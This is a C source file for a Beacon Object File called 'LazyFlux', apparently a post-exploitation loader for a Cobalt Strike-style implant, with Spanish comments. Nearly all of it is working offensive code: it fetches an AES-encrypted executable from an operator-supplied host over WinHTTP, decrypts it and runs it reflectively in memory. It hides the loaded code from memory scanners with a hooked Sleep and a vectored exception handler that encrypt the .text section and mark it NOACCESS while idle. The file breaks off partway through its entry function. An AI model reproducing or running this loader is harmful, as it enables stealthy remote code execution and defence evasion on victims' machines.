#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

// ================================
// TIPOS DE WINDOWS FALTANTES (BOF)
// ================================
typedef void* HINTERNET;
typedef void* HCRYPTPROV;
typedef void* HCRYPTHASH;
typedef void* HCRYPTKEY;
typedef ULONG NTSTATUS;
typedef WORD ALG_ID;
typedef const wchar_t* LPCWSTR;
typedef wchar_t* LPWSTR;
typedef const char* LPCSTR;
typedef char* LPSTR;
typedef long LONG;
typedef unsigned long DWORD;
typedef unsigned short WORD;
typedef void* LPVOID;
typedef void* HANDLE;
typedef int BOOL;
typedef unsigned int UINT;
typedef unsigned long long DWORD_PTR;
typedef DWORD* LPDWORD;
typedef BYTE* LPBYTE;
typedef const void* LPCVOID;
typedef void* HINTERNET;
typedef void* HCRYPTPROV;
typedef void* HCRYPTHASH;
typedef void* HCRYPTKEY;
typedef ULONG NTSTATUS;
typedef WORD ALG_ID;
typedef DWORD_PTR* LPDWORD_PTR;
typedef struct _MODULEINFO { LPVOID lpBaseOfDll; DWORD SizeOfImage; LPVOID EntryPoint; } MODULEINFO, *LPMODULEINFO;

#define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0)
#define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)

#define PROV_RSA_AES 24
#define CRYPT_VERIFYCONTEXT 0xF0000000
#define CALG_SHA_256 0x0000800C
#define CALG_AES_256 0x00006610

#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
#define WINHTTP_NO_PROXY_NAME NULL
#define WINHTTP_NO_PROXY_BYPASS NULL
#define WINHTTP_NO_REFERER NULL
#define WINHTTP_DEFAULT_ACCEPT_TYPES NULL
#define WINHTTP_NO_ADDITIONAL_HEADERS NULL
#define WINHTTP_NO_REQUEST_DATA NULL

// ================================
// IMPORTS DIRECTOS (BOF)
// ================================
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;
extern PVOID __imp_VirtualAlloc;
extern PVOID __imp_VirtualFree;
extern PVOID __imp_VirtualProtect;
extern PVOID __imp_Sleep;
extern PVOID __imp_CreateThread;
extern PVOID __imp_WaitForSingleObject;
extern PVOID __imp_CloseHandle;
extern PVOID __imp_MultiByteToWideChar;
extern PVOID __imp_WideCharToMultiByte;
extern PVOID __imp_LocalAlloc;
extern PVOID __imp_LocalFree;
extern PVOID __imp_RtlZeroMemory;
extern PVOID __imp_RtlCopyMemory;
extern PVOID __imp_GetCurrentProcess;

// ================================
// TIPOS
// ================================
typedef struct { LPVOID data; SIZE_T len; } DATA;
typedef struct { BYTE stub[16]; FARPROC origSleep; } SLEEP_HOOK;
typedef struct { LPVOID addr; SIZE_T size; BOOL enc; DWORD key; DWORD oldProt; } FLUX_CTX;

// ================================
// GLOBALES
// ================================
static SLEEP_HOOK g_hook = {0};
static FLUX_CTX   g_flux = {0};
static LPVOID     g_vehHandle = NULL;
static BOOL       g_enableFlux = FALSE;

// ================================
// AUX CRT-FREE
// ================================
static void* my_memcpy(void* d, const void* s, SIZE_T n) { char* D = (char*)d; const char* S = (const char*)s; while (n--) *D++ = *S++; return d; }
static int my_stricmp(const char* a, const char* b) { char c1, c2; while (*a && *b) { c1 = (*a >= 'A' && *a <= 'Z') ? *a + 32 : *a; c2 = (*b >= 'A' && *b <= 'Z') ? *b + 32 : *b; if (c1 != c2) break; a++; b++; } return (int)c1 - (int)c2; }

// ================================
// VEH
// ================================
static LONG CALLBACK VEH(PEXCEPTION_POINTERS p) {
    if (!p || !p->ExceptionRecord || !p->ContextRecord) return EXCEPTION_CONTINUE_SEARCH;
    if (p->ExceptionRecord->ExceptionCode != 0xC0000005) return EXCEPTION_CONTINUE_SEARCH;
    ULONG64 ip = p->ContextRecord->Rip;
    ULONG64 base = (ULONG64)g_flux.addr;
    ULONG64 end = base + g_flux.size;
    if (ip >= base && ip < end) {
        BeaconPrintf(CALLBACK_OUTPUT, "[VEH] AV en .text – descifrando y restaurando RX\n");
        DWORD old;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_READWRITE, &old);
        if (g_flux.enc) {
            BYTE* b = (BYTE*)g_flux.addr;
            for (SIZE_T i = 0; i < g_flux.size; i++) b[i] ^= (BYTE)(g_flux.key >> (8 * (i & 3)));
            g_flux.enc = FALSE;
        }
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_EXECUTE_READ, &old);
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

// ================================
// TRAMPOLÍN + HOOK SLEEP
// ================================
static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup) {
    BYTE tramp[16] = { 0x48, 0xB8, 0,0,0,0,0,0,0,0, 0xFF, 0xE0 };
    *(LPVOID*)(tramp + 2) = hook;
    DWORD old;
    if (!((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, PAGE_EXECUTE_READWRITE, &old)) return FALSE;
    my_memcpy(backup, target, 16);
    my_memcpy(target, tramp, 16);
    typedef LONG (NTAPI *pNtFlush)(HANDLE, PVOID, ULONG);
    pNtFlush fnFlush = (pNtFlush)((FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress)(
                           (HMODULE)((HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA)("ntdll.dll"), "NtFlushInstructionCache");
    if (fnFlush) fnFlush(((HANDLE(WINAPI*)(void))__imp_GetCurrentProcess)(), target, 16);
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, old, &old);
    return TRUE;
}

static void RemoveHook(BYTE* target, BYTE* backup) {
    DWORD old;
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, PAGE_EXECUTE_READWRITE, &old);
    my_memcpy(target, backup, 16);
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, old, &old);
}

static void WINAPI HookedSleep(DWORD ms) {
    if (g_flux.addr && g_flux.size && !g_flux.enc) {
        BeaconPrintf(CALLBACK_OUTPUT, "[SLEEP] Cifrando .text\n");
        DWORD old;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_READWRITE, &old);
        BYTE* b = (BYTE*)g_flux.addr;
        for (SIZE_T i = 0; i < g_flux.size; i++) b[i] ^= (BYTE)(g_flux.key >> (8 * (i & 3)));
        g_flux.enc = TRUE;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_NOACCESS, &old);
    }

    RemoveHook((BYTE*)g_hook.origSleep, g_hook.stub);
    ((void(WINAPI*)(DWORD))g_hook.origSleep)(ms);
    InstallHook((BYTE*)g_hook.origSleep, (LPVOID)HookedSleep, g_hook.stub);

    if (g_flux.addr && g_flux.size && g_flux.enc) {
        BeaconPrintf(CALLBACK_OUTPUT, "[SLEEP] Descifrando .text\n");
        DWORD old;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_READWRITE, &old);
        BYTE* b = (BYTE*)g_flux.addr;
        for (SIZE_T i = 0; i < g_flux.size; i++) b[i] ^= (BYTE)(g_flux.key >> (8 * (i & 3)));
        g_flux.enc = FALSE;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_EXECUTE_READ, &old);
    }
}

// ================================
// PE LOADER (YA LO TENÍAS)
// ================================
char* GetNTHeaders(char* pe_buffer) {
    if (!pe_buffer) return NULL;
    IMAGE_DOS_HEADER* idh = (IMAGE_DOS_HEADER*)pe_buffer;
    if (idh->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    LONG pe_offset = idh->e_lfanew;
    if (pe_offset > 1024) return NULL;
    IMAGE_NT_HEADERS* inh = (IMAGE_NT_HEADERS*)(pe_buffer + pe_offset);
    if (inh->Signature != IMAGE_NT_SIGNATURE) return NULL;
    return (char*)inh;
}

IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id) {
    if (dir_id >= IMAGE_NUMBEROF_DIRECTORY_ENTRIES) return NULL;
    char* nt = GetNTHeaders((char*)pe_buffer);
    if (!nt) return NULL;
    IMAGE_NT_HEADERS* nth = (IMAGE_NT_HEADERS*)nt;
    IMAGE_DATA_DIRECTORY* dir = &nth->OptionalHeader.DataDirectory[dir_id];
    return dir->VirtualAddress ? dir : NULL;
}

BOOL RepairIAT(PVOID modulePtr) {
    IMAGE_DATA_DIRECTORY* importsDir = GetPEDirectory(modulePtr, IMAGE_DIRECTORY_ENTRY_IMPORT);
    if (!importsDir) return FALSE;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    size_t maxSize = importsDir->Size;
    size_t impAddr = importsDir->VirtualAddress;
    IMAGE_IMPORT_DESCRIPTOR* lib_desc = NULL;
    size_t parsedSize = 0;

    for (; parsedSize < maxSize; parsedSize += sizeof(IMAGE_IMPORT_DESCRIPTOR)) {
        lib_desc = (IMAGE_IMPORT_DESCRIPTOR*)((char*)modulePtr + impAddr + parsedSize);
        if (lib_desc->OriginalFirstThunk == 0 && lib_desc->FirstThunk == 0) break;
        LPSTR lib_name = (LPSTR)((char*)modulePtr + lib_desc->Name);
        if (!lib_name) continue;

        size_t call_via = lib_desc->FirstThunk;
        size_t thunk_addr = lib_desc->OriginalFirstThunk ? lib_desc->OriginalFirstThunk : lib_desc->FirstThunk;
        if (!thunk_addr) continue;

        size_t offsetField = 0;
        size_t offsetThunk = 0;

        while (1) {
            IMAGE_THUNK_DATA* fieldThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + call_via + offsetField);
            IMAGE_THUNK_DATA* orginThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + thunk_addr + offsetThunk);

            if (orginThunk->u1.AddressOfData == 0) break;

            if (IMAGE_SNAP_BY_ORDINAL(orginThunk->u1.Ordinal)) {
                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), (LPCSTR)IMAGE_ORDINAL(orginThunk->u1.Ordinal));
                fieldThunk->u1.Function = (ULONG_PTR)addr;
            } else {
                PIMAGE_IMPORT_BY_NAME by_name = (PIMAGE_IMPORT_BY_NAME)((char*)modulePtr + orginThunk->u1.AddressOfData);
                LPSTR func_name = (LPSTR)by_name->Name;
                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), func_name);
                fieldThunk->u1.Function = (ULONG_PTR)addr;
            }

            if (fieldThunk->u1.Function == 0) break;

            offsetField += sizeof(IMAGE_THUNK_DATA);
            offsetThunk += sizeof(IMAGE_THUNK_DATA);
        }
    }
    return TRUE;
}

DWORD WINAPI RunPE(LPVOID lpParameter) {
    void (*entryPoint)() = (void(*)())lpParameter;
    entryPoint();
    return 0;
}

void PELoader(char* data, DWORD datasize) {
    if (!data || datasize == 0) return;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);
    typedef HANDLE (WINAPI *pCreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef DWORD (WINAPI *pWaitForSingleObject_t)(HANDLE, DWORD);
    typedef BOOL (WINAPI *pCloseHandle_t)(HANDLE);

    pVirtualAlloc_t pVirtualAlloc_fn = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree_fn = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");
    pCreateThread_t pCreateThread_fn = (pCreateThread_t)pGetProcAddress(hKernel32, "CreateThread");
    pWaitForSingleObject_t pWaitForSingleObject_fn = (pWaitForSingleObject_t)pGetProcAddress(hKernel32, "WaitForSingleObject");
    pCloseHandle_t pCloseHandle_fn = (pCloseHandle_t)pGetProcAddress(hKernel32, "CloseHandle");

    IMAGE_NT_HEADERS* ntHeader = (IMAGE_NT_HEADERS*)GetNTHeaders(data);
    if (!ntHeader) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid PE header\n");
        return;
    }

    IMAGE_DATA_DIRECTORY* relocDir = GetPEDirectory(data, IMAGE_DIRECTORY_ENTRY_BASERELOC);
    LPVOID preferAddr = (LPVOID)ntHeader->OptionalHeader.ImageBase;

    HMODULE hNtdll = pLoadLibraryA("ntdll.dll");
    if (hNtdll) {
        typedef NTSTATUS (*NtUnmapViewOfSection_t)(HANDLE, PVOID);
        NtUnmapViewOfSection_t NtUnmapViewOfSection = (NtUnmapViewOfSection_t)pGetProcAddress(hNtdll, "NtUnmapViewOfSection");
        if (NtUnmapViewOfSection) NtUnmapViewOfSection((HANDLE)(LONG_PTR)-1, preferAddr);
    }

    BYTE* pImageBase = (BYTE*)pVirtualAlloc_fn(preferAddr, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!pImageBase && relocDir) {
        pImageBase = (BYTE*)pVirtualAlloc_fn(NULL, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    }
    if (!pImageBase) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualAlloc failed\n");
        return;
    }

    ntHeader->OptionalHeader.ImageBase = (ULONG_PTR)pImageBase;
    my_memcpy(pImageBase, data, ntHeader->OptionalHeader.SizeOfHeaders);

    IMAGE_SECTION_HEADER* sec = (IMAGE_SECTION_HEADER*)((char*)ntHeader + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + ntHeader->FileHeader.SizeOfOptionalHeader);
    for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        if (sec[i].PointerToRawData + sec[i].SizeOfRawData > datasize) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Section %d out of bounds\n", i);
            pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
            return;
        }
        my_memcpy(pImageBase + sec[i].VirtualAddress, data + sec[i].PointerToRawData, sec[i].SizeOfRawData);
    }

    if (!RepairIAT(pImageBase)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] IAT repair failed\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    // === FLUCTUACIÓN OPCIONAL ===
    if (g_enableFlux) {
        for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
            if (my_stricmp((char*)sec[i].Name, ".text") == 0) {
                g_flux.addr = pImageBase + sec[i].VirtualAddress;
                g_flux.size = sec[i].SizeOfRawData;
                g_flux.key  = 0xDEADBEEF;
                g_flux.enc  = FALSE;

                // VEH
                FARPROC pAddVeh = pGetProcAddress(hKernel32, "AddVectoredExceptionHandler");
                if (pAddVeh) {
                    g_vehHandle = ((PVOID(WINAPI*)(ULONG, PVECTORED_EXCEPTION_HANDLER))pAddVeh)(1, VEH);
                    BeaconPrintf(CALLBACK_OUTPUT, "[+] VEH instalado\n");
                }

                // Sleep hook
                g_hook.origSleep = pGetProcAddress(hKernel32, "Sleep");
                if (g_hook.origSleep) {
                    if (InstallHook((BYTE*)g_hook.origSleep, (LPVOID)HookedSleep, g_hook.stub)) {
                        BeaconPrintf(CALLBACK_OUTPUT, "[+] Sleep hook instalado\n");
                    }
                }

                // Marcar .text como NOACCESS
                DWORD old;
                ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_NOACCESS, &old);
                BeaconPrintf(CALLBACK_OUTPUT, "[+] .text marcado como NOACCESS\n");
                break;
            }
        }
    }

    ULONG_PTR entryPoint = (ULONG_PTR)pImageBase + ntHeader->OptionalHeader.AddressOfEntryPoint;
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Starting PE at %p\n", (void*)entryPoint);

    HANDLE hThread = pCreateThread_fn(NULL, 0, RunPE, (LPVOID)entryPoint, 0, NULL);
    if (hThread) {
        pWaitForSingleObject_fn(hThread, INFINITE);
        pCloseHandle_fn(hThread);
    } else {
        void (*ep)() = (void(*)())entryPoint;
        ep();
    }
}

// ================================
// AES DECRYPT (YA LO TENÍAS)
// ================================
void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen) {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hAdvapi32) return;

    typedef BOOL (*pCryptAcquireContextW)(HCRYPTPROV*, LPCWSTR, LPCWSTR, DWORD, DWORD);
    typedef BOOL (*pCryptCreateHash)(HCRYPTPROV, DWORD, HCRYPTKEY, DWORD, HCRYPTHASH*);
    typedef BOOL (*pCryptHashData)(HCRYPTHASH, BYTE*, DWORD, DWORD);
    typedef BOOL (*pCryptDeriveKey)(HCRYPTPROV, DWORD, HCRYPTHASH, DWORD, HCRYPTKEY*);
    typedef BOOL (*pCryptDecrypt)(HCRYPTKEY, HCRYPTHASH, BOOL, DWORD, BYTE*, DWORD*);
    typedef BOOL (*pCryptDestroyKey)(HCRYPTKEY);
    typedef BOOL (*pCryptDestroyHash)(HCRYPTHASH);
    typedef BOOL (*pCryptReleaseContext)(HCRYPTPROV, DWORD);

    pCryptAcquireContextW pCryptAcquireContextW_fn = (pCryptAcquireContextW)pGetProcAddress(hAdvapi32, "CryptAcquireContextW");
    pCryptCreateHash pCryptCreateHash_fn = (pCryptCreateHash)pGetProcAddress(hAdvapi32, "CryptCreateHash");
    pCryptHashData pCryptHashData_fn = (pCryptHashData)pGetProcAddress(hAdvapi32, "CryptHashData");
    pCryptDeriveKey pCryptDeriveKey_fn = (pCryptDeriveKey)pGetProcAddress(hAdvapi32, "CryptDeriveKey");
    pCryptDecrypt pCryptDecrypt_fn = (pCryptDecrypt)pGetProcAddress(hAdvapi32, "CryptDecrypt");
    pCryptDestroyKey pCryptDestroyKey_fn = (pCryptDestroyKey)pGetProcAddress(hAdvapi32, "CryptDestroyKey");
    pCryptDestroyHash pCryptDestroyHash_fn = (pCryptDestroyHash)pGetProcAddress(hAdvapi32, "CryptDestroyHash");
    pCryptReleaseContext pCryptReleaseContext_fn = (pCryptReleaseContext)pGetProcAddress(hAdvapi32, "CryptReleaseContext");

    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    HCRYPTKEY hKey = 0;

    if (!pCryptAcquireContextW_fn(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) return;
    if (!pCryptCreateHash_fn(hProv, CALG_SHA_256, 0, 0, &hHash)) goto cleanup;
    if (!pCryptHashData_fn(hHash, (BYTE*)key, keyLen, 0)) goto cleanup;
    if (!pCryptDeriveKey_fn(hProv, CALG_AES_256, hHash, 0, &hKey)) goto cleanup;
    if (!pCryptDecrypt_fn(hKey, 0, TRUE, 0, (BYTE*)data, dataLen)) goto cleanup;

cleanup:
    if (hKey) pCryptDestroyKey_fn(hKey);
    if (hHash) pCryptDestroyHash_fn(hHash);
    if (hProv) pCryptReleaseContext_fn(hProv, 0);
}

// ================================
// DOWNLOAD (YA LO TENÍAS)
// ================================
DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD),
             BOOL (WINAPI *pVirtualFree_fn)(LPVOID, SIZE_T, DWORD)) {
    DATA data = {0};
    unsigned char* buffer = NULL;
    size_t buffer_capacity = 0;
    size_t buffer_size = 0;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hWinHttp = pLoadLibraryA("winhttp.dll");
    if (!hWinHttp) return data;

    typedef HINTERNET (*pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpConnect)(HINTERNET, LPCWSTR, WORD, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpOpenRequest)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD);
    typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);
    typedef BOOL (WINAPI *pWinHttpReceiveResponse)(HINTERNET, LPVOID);
    typedef BOOL (WINAPI *pWinHttpQueryDataAvailable)(HINTERNET, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpReadData)(HINTERNET, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpCloseHandle)(HINTERNET);

    pWinHttpOpen pWinHttpOpen_fn = (pWinHttpOpen)pGetProcAddress(hWinHttp, "WinHttpOpen");
    pWinHttpConnect pWinHttpConnect_fn = (pWinHttpConnect)pGetProcAddress(hWinHttp, "WinHttpConnect");
    pWinHttpOpenRequest pWinHttpOpenRequest_fn = (pWinHttpOpenRequest)pGetProcAddress(hWinHttp, "WinHttpOpenRequest");
    pWinHttpSendRequest pWinHttpSendRequest_fn = (pWinHttpSendRequest)pGetProcAddress(hWinHttp, "WinHttpSendRequest");
    pWinHttpReceiveResponse pWinHttpReceiveResponse_fn = (pWinHttpReceiveResponse)pGetProcAddress(hWinHttp, "WinHttpReceiveResponse");
    pWinHttpQueryDataAvailable pWinHttpQueryDataAvailable_fn = (pWinHttpQueryDataAvailable)pGetProcAddress(hWinHttp, "WinHttpQueryDataAvailable");
    pWinHttpReadData pWinHttpReadData_fn = (pWinHttpReadData)pGetProcAddress(hWinHttp, "WinHttpReadData");
    pWinHttpCloseHandle pWinHttpCloseHandle_fn = (pWinHttpCloseHandle)pGetProcAddress(hWinHttp, "WinHttpCloseHandle");

    if (!pWinHttpOpen_fn || !pWinHttpConnect_fn || !pWinHttpOpenRequest_fn || !pWinHttpSendRequest_fn ||
        !pWinHttpReceiveResponse_fn || !pWinHttpQueryDataAvailable_fn || !pWinHttpReadData_fn || !pWinHttpCloseHandle_fn) return data;

    HINTERNET hSession = pWinHttpOpen_fn(L"LazyFlux-Loader/1.0", 0, NULL, NULL, 0);
    if (!hSession) return data;
    HINTERNET hConnect = pWinHttpConnect_fn(hSession, whost, (WORD)port, 0);
    if (!hConnect) { pWinHttpCloseHandle_fn(hSession); return data; }
    HINTERNET hRequest = pWinHttpOpenRequest_fn(hConnect, L"GET", wresource, NULL, NULL, NULL, 0);
    if (!hRequest) { pWinHttpCloseHandle_fn(hConnect); pWinHttpCloseHandle_fn(hSession); return data; }
    if (!pWinHttpSendRequest_fn(hRequest, NULL, 0, NULL, 0, 0, 0)) goto cleanup;
    if (!pWinHttpReceiveResponse_fn(hRequest, NULL)) goto cleanup;

    DWORD dwSize = 0;
    while (pWinHttpQueryDataAvailable_fn(hRequest, &dwSize) && dwSize > 0) {
        char* tmp = (char*)pVirtualAlloc_fn(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!tmp) break;
        DWORD read = 0;
        if (!pWinHttpReadData_fn(hRequest, tmp, dwSize, &read)) { pVirtualFree_fn(tmp, 0, MEM_RELEASE); break; }
        if (buffer_size + read > buffer_capacity) {
            size_t new_cap = (buffer_size + read) * 2;
            unsigned char* new_buf = (unsigned char*)pVirtualAlloc_fn(NULL, new_cap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!new_buf) { pVirtualFree_fn(tmp, 0, MEM_RELEASE); break; }
            if (buffer) { my_memcpy(new_buf, buffer, buffer_size); pVirtualFree_fn(buffer, 0, MEM_RELEASE); }
            buffer = new_buf;
            buffer_capacity = new_cap;
        }
        my_memcpy(buffer + buffer_size, tmp, read);
        buffer_size += read;
        pVirtualFree_fn(tmp, 0, MEM_RELEASE);
        dwSize = 0;
    }

    if (buffer_size) {
        data.data = pVirtualAlloc_fn(NULL, buffer_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (data.data) {
            my_memcpy(data.data, buffer, buffer_size);
            data.len = buffer_size;
        }
    }
    if (buffer) pVirtualFree_fn(buffer, 0, MEM_RELEASE);

cleanup:
    pWinHttpCloseHandle_fn(hRequest);
    pWinHttpCloseHandle_fn(hConnect);
    pWinHttpCloseHandle_fn(hSession);

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef BOOL (WINAPI *pFreeLibrary)(HMODULE);
    pFreeLibrary pFreeLibrary_fn = (pFreeLibrary)pGetProcAddress(hKernel32, "FreeLibrary");
    if (pFreeLibrary_fn) pFreeLibrary_fn(hWinHttp);

    return data;
}

// ================================
// PARSER ARGS
// ================================
static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOOL* flux) {
    char buf[256] = {0};
    if (alen >= sizeof(buf)) alen = sizeof(buf) - 1;
    my_memcpy(buf, args, alen);
    buf[alen] = 0;

    int i = 0, h = 0, p = 0, f1 = 0, f2 = 0;
    while (buf[i] && buf[i] != ':' && h < 63) host[h++] = buf[i++];
    host[h] = 0;
    if (buf[i] != ':') return;
    i++;
    while (buf[i] && buf[i] != '/' && p < 63) {
        if (buf[i] < '0' || buf[i] > '9') return;
        *port = *port * 10 + (buf[i++] - '0');
    }
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && buf[i] != '/' && f1 < 63) pe[f1++] = buf[i++];
    pe[f1] = 0;
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && buf[i] != ' ' && f2 < 63) key[f2++] = buf[i++];
    key[f2] = 0;
    if (buf[i] == ' ' && buf[i+1] == '1') *flux = TRUE;
}

// ================================
// GO
// ================================
void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[LazyFlux] Iniciando...\n");

    char host[64] = {0};
    int  port = 0;
    char pe[64] = {0};
    char key[64] = {0};
    BOOL flux = FALSE;

    ParseArgs(args, alen, host, &port, pe, key, &flux);
    g_enableFlux = flux;

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Parsed: %s:%d/%s/%s flux=%d\n", host, port, pe, key, flux);

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pMultiByteToWideChar pMultiByteToWideChar_fn = (pMultiByteToWideChar)pGetProcAddress(hKernel32, "MultiByteToWideChar");
    pVirtualAlloc_t pVirtualAlloc_fn = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree_fn = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    wchar_t* whost = NULL;
    wchar_t* wpe = NULL;
    wchar_t* wkey = NULL;
    DATA PE = {0};
    DATA keyData = {0};

    int len = pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    whost = (wchar_t*)pVirtualAlloc_fn(NULL, len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!whost) goto cleanup;
    pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, whost, len);

    len = pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wpe = (wchar_t*)pVirtualAlloc_fn(NULL, len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wpe) goto cleanup;
    pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, wpe, len);

    len = pMultiByteToWideChar_fn(CP_UTF8, 0, key, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wkey = (wchar_t*)pVirtualAlloc_fn(NULL, len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wkey) goto cleanup;
